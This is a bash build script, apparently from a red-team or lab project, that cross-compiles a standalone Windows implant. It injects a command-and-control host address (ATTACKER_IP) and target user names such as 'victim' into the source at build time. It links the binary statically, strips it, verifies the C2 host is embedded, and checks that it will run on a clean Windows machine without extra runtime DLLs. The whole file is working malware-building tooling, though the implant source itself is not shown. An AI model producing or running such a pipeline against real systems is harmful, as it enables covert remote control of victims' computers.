#!/bin/bash
# Build the STANDALONE single-file implant (no DLL) — same config contract as
# build_dll.sh: dll.cpp carries the literal "ATTACKER_IP" placeholder; the real
# C2 host is injected at build time. Without ATTACKER_IP the build aborts.
#
#   ATTACKER_IP=$(ipconfig getifaddr en0) bash build_standalone.sh
#
# Mechanics: standalone.cpp #includes dll.cpp, so we generate dll.gen.cpp
# (placeholder substituted) and standalone.gen.cpp (include line redirected),
# compile the generated TU, then clean it up — sources stay placeholder-clean.
set -euo pipefail
cd "$(dirname "$(readlink -f "$0" 2>/dev/null || echo "$0")")"
: "${ATTACKER_IP:?ERROR: set ATTACKER_IP=<c2 host>, e.g. ATTACKER_IP=\$(ipconfig getifaddr en0) bash build_standalone.sh}"

CXX=x86_64-w64-mingw32-g++
GEN_D=dll.gen.cpp          # must end in .cpp — g++ detects language by extension
GEN_S=standalone.gen.cpp

sed "s/\"ATTACKER_IP\"/\"$ATTACKER_IP\"/" dll.cpp > "$GEN_D"
if ! grep -q "\"$ATTACKER_IP\"" "$GEN_D"; then
    echo "FATAL: placeholder \"ATTACKER_IP\" not found in dll.cpp — has it been renamed?"
    rm -f "$GEN_D" "$GEN_S"; exit 1
fi
STAGE_USERS="${STAGE_USERS:-victim,redstd}"
sed 's|#include "dll.cpp"|#include "dll.gen.cpp"|' standalone.cpp \
  | sed "s/\"STAGE_USERS\"/\"$STAGE_USERS\"/" > "$GEN_S"
if ! grep -q "\"$STAGE_USERS\"" "$GEN_S"; then
    echo "FATAL: STAGE_USERS placeholder missing from standalone.cpp"
    rm -f "$GEN_D" "$GEN_S"; exit 1
fi
echo "stage users injected: $STAGE_USERS"
if ! grep -q 'include "dll.gen.cpp"' "$GEN_S"; then
    echo "FATAL: standalone.cpp no longer includes \"dll.cpp\" — update this script"
    rm -f "$GEN_D" "$GEN_S"; exit 1
fi
echo "c2 host injected: $ATTACKER_IP"

STD_CPP_A=$("$CXX" -print-file-name=libstdc++.a)
WINPTHREAD_A=$("$CXX" -print-file-name=libwinpthread.a)
echo "static archives: $STD_CPP_A | $WINPTHREAD_A"
"$CXX" -static -static-libgcc -mwindows -o standalone.exe "$GEN_S" \
    "$STD_CPP_A" "$WINPTHREAD_A" \
    -lws2_32 -lshlwapi -lshell32 -ladvapi32 -lnetapi32 \
    -lpdh -lpsapi -liphlpapi -lwtsapi32 -loleaut32 \
    -std=c++17 -O2 -fpermissive
BUILD_EXIT=$?
rm -f "$GEN_D" "$GEN_S"
echo "BUILD_EXIT=$BUILD_EXIT"

# Strip FIRST, then verify against the exact shipped bytes (see build_dll.sh
# notes: pooled strings + unstripped sections caused false failures before).
x86_64-w64-mingw32-strip -s standalone.exe

HAS_IP=$(strings standalone.exe | grep -cx "$ATTACKER_IP" || true)
[ "${HAS_IP:-0}" -ge 1 ] || { echo "FATAL: $ATTACKER_IP not found embedded in standalone.exe"; exit 1; }
HAS_PH=$(strings standalone.exe | grep -cx "ATTACKER_IP" || true)
[ "${HAS_PH:-0}" -eq 0 ] || { echo "FATAL: unsubstituted placeholder survived"; exit 1; }
echo "verified: embedded host = $ATTACKER_IP, no placeholder residue"

# NO auto-staging (user rule 2026-12: artifacts stay where they are built;
# copy to c2_server/ or VM shares only when explicitly asked).

ls -lh standalone.exe
echo "=== dependent DLLs (must be Windows system DLLs only) ==="
x86_64-w64-mingw32-objdump -p standalone.exe | grep "DLL Name:" | sort -u

# gate: no mingw-runtime DLLs in the import table (a clean Windows must not
# need libwinpthread/libstdc++/libgcc sidecars)
! x86_64-w64-mingw32-objdump -p standalone.exe | \
  grep -qiE "libpython|libssl|libcrypto|libwinpthread|libstdc-|libgcc" && echo IMPORTS_OK
exit 0
